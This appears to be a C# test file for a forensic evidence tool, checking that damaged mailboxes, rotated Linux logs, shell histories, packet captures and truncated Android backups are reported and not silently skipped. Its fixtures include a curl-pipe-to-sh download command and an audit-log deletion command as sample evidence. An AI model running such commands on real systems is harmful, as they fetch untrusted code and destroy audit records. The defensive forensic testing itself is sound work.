using System.IO.Compression;
using System.Text;
using Cinder.App.ViewModels.Tools;
using Cinder.Core.Diagnostics;
using Cinder.Core.Evidence;
using Cinder.Core.Export;
using FluentAssertions;
using Xunit;

namespace Cinder.App.Tests;

/// <summary>Mail, Linux, capture and phone-backup reading used to pass over damaged or surplus evidence without a word.</summary>
public sealed class FormerlySilentGapsTests : IDisposable
{
    private readonly string _dir = Directory.CreateTempSubdirectory("cinder-gaps-").FullName;

    public void Dispose() => Directory.Delete(_dir, recursive: true);

    private string Write(string relative, byte[] content)
    {
        var path = Path.Combine(_dir, relative.Replace('/', Path.DirectorySeparatorChar));
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllBytes(path, content);
        return path;
    }

    private string Write(string relative, string content) => Write(relative, Encoding.UTF8.GetBytes(content));

    private static byte[] Gzip(string text)
    {
        using var ms = new MemoryStream();
        using (var z = new GZipStream(ms, CompressionLevel.Optimal)) z.Write(Encoding.UTF8.GetBytes(text));
        return ms.ToArray();
    }

    private static List<Dictionary<string, string?>> Cells(SidecarToolViewModel tool) =>
        [.. tool.Rows.Select(r => TabularExporter.ToDictionary(r).ToDictionary(kv => kv.Key, kv => kv.Value?.ToString()))];

    // ---------------------------------------------------------------- PST

    // Stands in for libpff: one good folder, one that cannot be listed, one bad item.
    private const string FakePypff = """
        import datetime
        class M:
            subject = "Hello"; sender_name = "Ann"; number_of_attachments = 2
            client_submit_time = datetime.datetime(2024, 1, 2, 3, 4, 5)
            delivery_time = datetime.datetime(2024, 1, 2, 3, 9, 0)
        class F:
            def __init__(self, name, items=(), subs=()):
                self.name, self.items, self.subs = name, items, subs
            number_of_sub_folders = property(lambda self: len(self.subs))
            def get_sub_folder(self, i): return self.subs[i]
            @property
            def number_of_sub_messages(self):
                if self.items is None: raise IOError("bad node")
                return len(self.items)
            def get_sub_message(self, i):
                if self.items[i] is None: raise IOError("bad block")
                return self.items[i]
        class file:
            def open(self, path): self.crash = path.endswith("crash.pst")
            def close(self):
                if self.crash: raise IOError("lost the tail")
            def get_root_folder(self):
                return F("", (), (F("Inbox", (M(), None, M())), F("Broken", None, (F("Below", (M(),)),))))
        """;

    [Fact]
    public void A_mailbox_names_the_folders_and_items_it_could_not_read()
    {
        var python = ExecutableResolver.Resolve(OperatingSystem.IsWindows() ? "python.exe" : "python3");
        if (python is null) return;   // no Python here: ReadPstLines is covered below
        var modules = Path.Combine(_dir, "modules");
        Write("modules/pypff.py", FakePypff);
        var before = Environment.GetEnvironmentVariable("PYTHONPATH");
        Environment.SetEnvironmentVariable("PYTHONPATH", modules);
        try
        {
            var result = EmailTool.ReadPst(python, Write("mail.pst", "x"), budget: 100, CancellationToken.None);

            result.Truncated.Should().BeFalse();
            result.Rows.Should().HaveCount(4, "three good items and a row for the bad one");
            var first = TabularExporter.ToDictionary(result.Rows[0]);
            first["Source"].Should().Be("/Inbox");
            first["Sent"].Should().Be("2024-01-02 03:04:05Z", "the time it was sent, not the time it arrived");
            first["Received"].Should().Be("2024-01-02 03:09:00Z");
            TabularExporter.ToDictionary(result.Rows[3])["Source"].Should().Be("/Broken/Below", "a folder's own damage does not hide its subfolders");
            result.Completeness!.Count(ScanGapKind.UnreadFolder).Should().Be(1);
            result.Completeness.Count(ScanGapKind.Damaged).Should().Be(1);

            EmailTool.ReadPst(python, Write("mail.pst", "x"), budget: 4, CancellationToken.None).Truncated.Should().BeFalse();
            EmailTool.ReadPst(python, Write("mail.pst", "x"), budget: 3, CancellationToken.None).Truncated.Should().BeTrue();

            var crashed = EmailTool.ReadPst(python, Write("crash.pst", "x"), budget: 100, CancellationToken.None);
            crashed.Rows.Should().HaveCount(4, "what was read before the reader failed is kept");
            crashed.TruncationReason.Should().Contain("lost the tail");
        }
        finally
        {
            Environment.SetEnvironmentVariable("PYTHONPATH", before);
        }
    }

    [Fact]
    public void Reader_output_that_makes_no_sense_is_counted_not_dropped()
    {
        var rows = new List<object>();
        var skips = new ScanCompleteness();
        const string Output = """
            {"folder":"/A","subject":"one"}
            {"folder":"/A","subj
            {"_unread":"/B","why":"bad node"}
            {"folder":"/A","subject":"two"}
            """;
        EmailTool.ReadPstLines(new StringReader(Output), "m.pst", rows, skips, budget: 2, CancellationToken.None).Should().BeFalse();
        rows.Should().HaveCount(2);
        skips.Count(ScanGapKind.Damaged).Should().Be(1);
        skips.Examples.Should().Contain(g => g.What == "m.pst: /B" && g.Reason == "bad node");
    }

    [Fact]
    public async Task A_file_named_mbox_with_no_messages_is_an_error_not_an_empty_mailbox()
    {
        var tool = new EmailTool();
        await tool.LoadEvidenceCommand.ExecuteAsync(Write("notes.mbox", "just some text\n"));
        tool.ErrorMessage.Should().Contain("has no messages in it");
    }

    // ---------------------------------------------------------------- Linux

    [Fact]
    public async Task Older_logs_kept_beside_the_current_one_are_read_too()
    {
        Write("var/log/auth.log", "Nov  2 10:00:00 host sshd: now\n");
        Write("var/log/auth.log.1", "Oct 20 10:00:00 host sshd: last week\n");
        Write("var/log/auth.log.10.gz", Gzip("Aug  1 10:00:00 host sshd: oldest\n"));
        Write("var/log/auth.log.2.gz", Gzip("Oct 10 10:00:00 host sshd: the break-in\n"));
        Write("var/log/syslog.3.xz", [0xFD, 0x37, 0x7A, 0x58, 0x5A, 0x00, 1, 2]);
        Write("var/log/authors.txt", "not a log this tool reads");
        var tool = new LinuxArtifactsTool();

        await tool.LoadEvidenceCommand.ExecuteAsync(_dir);

        var cells = Cells(tool);
        cells.Where(c => c["Category"] == "auth").Select(c => c["What"]![23..].Trim()).Should()
            .Equal(["d: now", "d: last week", "d: the break-in", "d: oldest"], (a, b) => a!.EndsWith(b[3..]));
        cells.Single(c => c["Category"] == "error")["What"].Should().Contain("xz");
        tool.Completeness!.Count(ScanGapKind.UnreadFile).Should().Be(1);
        cells.Should().NotContain(c => c["Source"]!.Contains("authors"));
    }

    [Fact]
    public async Task One_busy_log_does_not_push_out_the_files_after_it()
    {
        Write("var/log/syslog", string.Concat(Enumerable.Repeat("Nov  2 10:00:00 host x: y\n", LinuxArtifactsTool.RowBudget + 1)));
        Write("root/.bash_history", "rm -rf /var/log/audit\n");
        var tool = new LinuxArtifactsTool();

        await tool.LoadEvidenceCommand.ExecuteAsync(_dir);

        Cells(tool).Should().ContainSingle(c => c["Category"] == "shell").Which["Who"].Should().Be("root");
        tool.TruncationNotice.Should().Contain("only the first 50,000 entries are shown");
        tool.Rows.Should().HaveCount(LinuxArtifactsTool.RowBudget + 1);
    }

    [Fact]
    public async Task Fish_history_is_found_where_fish_keeps_it_with_the_time_of_each_command()
    {
        Write("home/ann/.local/share/fish/fish_history",
            "- cmd: curl http://203.0.113.9/x | sh\n  when: 1700000000\n  paths:\n    - x\n- cmd: ls\n");
        var tool = new LinuxArtifactsTool();

        await tool.LoadEvidenceCommand.ExecuteAsync(_dir);

        var cells = Cells(tool);
        cells.Should().HaveCount(2);
        cells[0]["What"].Should().Be("curl http://203.0.113.9/x | sh");
        cells[0]["Time"].Should().Be("2023-11-14 22:13:20Z");
        cells[0]["Who"].Should().Be("ann");
        cells[1]["Time"].Should().BeEmpty();
    }

    [Fact]
    public async Task Links_are_shown_and_not_followed_out_of_the_evidence()
    {
        var outside = Directory.CreateTempSubdirectory("cinder-examiner-").FullName;
        try
        {
            File.WriteAllText(Path.Combine(outside, ".bash_history"), "the examiner's own commands\n");
            Write("etc/passwd", "root:x:0:0::/root:/bin/sh\n");
            Directory.CreateDirectory(Path.Combine(_dir, "home"));
            Directory.CreateDirectory(Path.Combine(_dir, "root"));
            try
            {
                Directory.CreateSymbolicLink(Path.Combine(_dir, "home", "ann"), outside);
                File.CreateSymbolicLink(Path.Combine(_dir, "root", ".bash_history"), Path.Combine(outside, "missing"));
            }
            catch (IOException)
            {
                return;   // Windows without the right to make links
            }
            var tool = new LinuxArtifactsTool();

            await tool.LoadEvidenceCommand.ExecuteAsync(_dir);

            var cells = Cells(tool);
            cells.Should().NotContain(c => c["What"]!.Contains("examiner's own"));
            cells.Should().Contain(c => c["Category"] == "link" && c["Source"] == Path.Combine("root", ".bash_history"),
                "a history file pointed somewhere else is a finding, even when the target is gone");
            tool.Completeness!.Count(ScanGapKind.LinkNotFollowed).Should().BeGreaterThan(1);
        }
        finally
        {
            Directory.Delete(outside, recursive: true);
        }
    }

    [Fact]
    public async Task A_compressed_log_picked_on_its_own_is_unpacked_and_damage_in_it_is_stated()
    {
        var random = new Random(1);
        var text = string.Concat(Enumerable.Range(0, 20_000).Select(i => $"Nov  2 10:00:00 host x: {random.Next()}\n"));
        var packed = Gzip(text);
        var whole = new LinuxArtifactsTool();
        await whole.LoadEvidenceCommand.ExecuteAsync(Write("syslog.1.gz", packed));
        whole.Rows.Should().HaveCount(20_000);
        whole.IsTruncated.Should().BeFalse();

        var cut = new LinuxArtifactsTool();
        await cut.LoadEvidenceCommand.ExecuteAsync(Write("syslog.2.gz", packed[..(packed.Length / 2)]));
        cut.ErrorMessage.Should().BeNull();
        cut.Rows.Count.Should().BeInRange(1, 19_999);
        cut.IsTruncated.Should().BeTrue("half of the file is missing");
    }

    [Fact]
    public void Long_lines_are_kept_whole_up_to_a_stated_length()
    {
        var cuts = 0;
        var text = new string('a', 5_000) + "\r\n" + new string('b', LinuxArtifactsTool.MaxLine + 1) + "\n\nend";
        var lines = LinuxArtifactsTool.ReadLines(new StringReader(text), () => cuts++, CancellationToken.None).ToList();
        lines.Should().HaveCount(4);
        lines[0].Should().HaveLength(5_000);
        lines[1].Should().EndWith("b…").And.HaveLength(LinuxArtifactsTool.MaxLine + 1);
        lines[3].Should().Be("end");
        cuts.Should().Be(1);
    }

    // ---------------------------------------------------------------- captures

    [Fact]
    public async Task Packets_that_cannot_be_decoded_are_listed_and_counted()
    {
        using var ms = new MemoryStream();
        using (var w = new BinaryWriter(ms, Encoding.ASCII, leaveOpen: true))
        {
            w.Write(0xA1B2C3D4u); w.Write((ushort)2); w.Write((ushort)4); w.Write(0); w.Write(0u); w.Write(65535u); w.Write(1u);
            foreach (var body in new byte[][] { [1, 2, 3], [.. new byte[12], 0x08, 0x06, .. new byte[28]] })
            {
                w.Write(1_700_000_000u); w.Write(123_456u); w.Write((uint)body.Length); w.Write((uint)body.Length); w.Write(body);
            }
        }
        var tool = new NetworkTool();
        await tool.LoadEvidenceCommand.ExecuteAsync(Write("odd.pcap", ms.ToArray()));
        if (tool.ErrorMessage == NetworkTool.MissingLibraryMessage(OperatingSystem.IsWindows())) return;

        var cells = Cells(tool);
        cells.Should().HaveCount(2);
        cells[0]["Protocol"].Should().Be("not decoded");
        cells[0]["Time"].Should().Be("2023-11-14 22:13:20.123456Z");
        cells[1]["SourcePort"].Should().BeNullOrEmpty("an ARP frame has no port, which is not port 0");
        tool.Completeness!.Count(ScanGapKind.Damaged).Should().Be(1);
    }

    // ---------------------------------------------------------------- Android backup

    [Fact]
    public async Task A_backup_that_breaks_off_shows_the_files_before_the_break()
    {
        static byte[] Entry(string name, int size)
        {
            var h = new byte[512];
            Encoding.ASCII.GetBytes(name).CopyTo(h, 0);
            Encoding.ASCII.GetBytes("0000644\0").CopyTo(h, 100);
            Encoding.ASCII.GetBytes("0000000\0").CopyTo(h, 108);
            Encoding.ASCII.GetBytes("0000000\0").CopyTo(h, 116);
            Encoding.ASCII.GetBytes(Convert.ToString(size, 8).PadLeft(11, '0') + "\0").CopyTo(h, 124);
            Encoding.ASCII.GetBytes("14000000000\0").CopyTo(h, 136);
            h[156] = (byte)'0';
            Encoding.ASCII.GetBytes("ustar\00000").CopyTo(h, 257);
            h.AsSpan(148, 8).Fill((byte)' ');
            Encoding.ASCII.GetBytes(Convert.ToString(h.Sum(b => b), 8).PadLeft(6, '0') + "\0 ").CopyTo(h, 148);
            return [.. h, .. new byte[(size + 511) / 512 * 512]];
        }
        byte[] header = [.. "ANDROID BACKUP\n5\n0\nnone\n"u8];
        byte[] tar = [.. Entry("apps/com.a/f/one", 600), .. Entry("apps/com.a/f/two", 90_000)];

        var whole = new MobileTool();
        await whole.LoadEvidenceCommand.ExecuteAsync(Write("whole.ab", [.. header, .. tar, .. new byte[1024]]));
        whole.ErrorMessage.Should().BeNull();
        whole.Rows.Should().HaveCount(2);
        whole.IsTruncated.Should().BeFalse();

        // Almost every real backup is compressed.
        using var z = new MemoryStream();
        using (var deflate = new ZLibStream(z, CompressionLevel.Optimal, leaveOpen: true)) deflate.Write([.. tar, .. new byte[1024]]);
        byte[] packedHeader = [.. "ANDROID BACKUP\n5\n1\nnone\n"u8];
        var packed = new MobileTool();
        await packed.LoadEvidenceCommand.ExecuteAsync(Write("packed.ab", [.. packedHeader, .. z.ToArray()]));
        packed.ErrorMessage.Should().BeNull();
        packed.IsTruncated.Should().BeFalse();
        Cells(packed).Select(c => c["Path"]).Should().Equal("apps/com.a/f/one", "apps/com.a/f/two");

        var tool = new MobileTool();
        await tool.LoadEvidenceCommand.ExecuteAsync(Write("cut.ab", [.. header, .. tar[..^80_000]]));

        tool.ErrorMessage.Should().BeNull();
        tool.Rows.Should().NotBeEmpty();
        tool.IsTruncated.Should().BeTrue();
        tool.TruncationNotice.Should().Contain("before the backup broke off");
        tool.Completeness!.Count(ScanGapKind.Damaged).Should().Be(1);
    }
}
